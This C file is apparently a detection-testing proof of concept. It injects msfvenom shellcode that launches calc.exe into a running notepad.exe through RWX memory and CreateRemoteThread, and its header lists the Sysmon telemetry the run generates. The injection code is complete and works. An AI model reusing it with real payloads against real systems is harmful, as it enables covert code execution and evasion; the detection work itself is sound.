/*
 * POC 2 - Remote Thread Injection (RWX) with msfvenom shellcode (calc.exe)
 *
 * Variant: T1055 / Remote Thread Injection (Win32, RWX-backed)
 * Target:  notepad.exe (must be running)
 * Build:   gcc poc2-shellcode-calc.c -o poc2-shellcode-calc.exe
 *
 * Shellcode origin:
 *   msfvenom -p windows/x64/exec CMD=calc.exe -f c
 *
 * Purpose:
 *   Same call chain as POC 1, but the payload is an msfvenom shellcode
 *   that spawns calc.exe. The child process appears as if it were
 *   created by the victim (notepad.exe), which exercises the
 *   parent-child re-attribution problem the detector must solve.
 *
 * Telemetry produced (with the Sysmon config in detection/sysmonconfig.xml):
 *   - EventID 1  ProcessCreate           (attacker)
 *   - EventID 10 ProcessAccess           (GrantedAccess = 0x102A)
 *   - EventID 8  CreateRemoteThread      (source -> target = notepad.exe)
 *   - EventID 1  ProcessCreate           (calc.exe, ParentImage = notepad.exe)
 *   - EventID 5  ProcessTerminate        (attacker)
 */

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

#define TARGET_PROCESS_NAME "notepad.exe"

DWORD find_process(const char *name) {
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                DWORD pid = pe.th32ProcessID;
                CloseHandle(snap);
                return pid;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return 0;
}

int main() {
    // msfvenom -p windows/x64/exec CMD=calc.exe -f c
    unsigned char buf[] =
        "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
        "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
        "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
        "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
        "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
        "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
        "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
        "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
        "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
        "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
        "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
        "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
        "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
        "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
        "\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
        "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
        "\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
        "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
        "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
        "\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";
    
    DWORD pid = find_process(TARGET_PROCESS_NAME);
    if (!pid) {
        printf("[-] Could not find %s\n", TARGET_PROCESS_NAME);
        return 1;
    }
    
    printf("[+] %s found with PID %lu\n", TARGET_PROCESS_NAME, pid);
    
    DWORD desiredAccess = PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD;
    HANDLE hProc = OpenProcess(desiredAccess, FALSE, pid);
    if (!hProc) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        return 1;
    }
    
    printf("[+] OpenProcess OK\n");
    
    SIZE_T shellcode_size = sizeof(buf) - 1;
    
    LPVOID remote = VirtualAllocEx(hProc, NULL, shellcode_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) {
        printf("[-] VirtualAllocEx failed: %d\n", GetLastError());
        CloseHandle(hProc);
        return 1;
    }
    
    printf("[+] Allocated RWX memory at %p\n", remote);
    
    if (!WriteProcessMemory(hProc, remote, buf, shellcode_size, NULL)) {
        printf("[-] WriteProcessMemory failed: %d\n", GetLastError());
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
    
    printf("[+] Wrote payload (%zu bytes)\n", shellcode_size);
    
    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %d\n", GetLastError());
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
    
    printf("[+] Remote thread created\n");
    printf("[+] calc.exe should launch from notepad.exe\n");
    
    Sleep(1000);
    
    DWORD exit_code;
    GetExitCodeThread(hThread, &exit_code);
    printf("[+] Thread exit code: %lu (0x%lX)\n", exit_code, exit_code);
    
    CloseHandle(hThread);
    CloseHandle(hProc);
    
    ExitProcess(0);
    return 0;
}
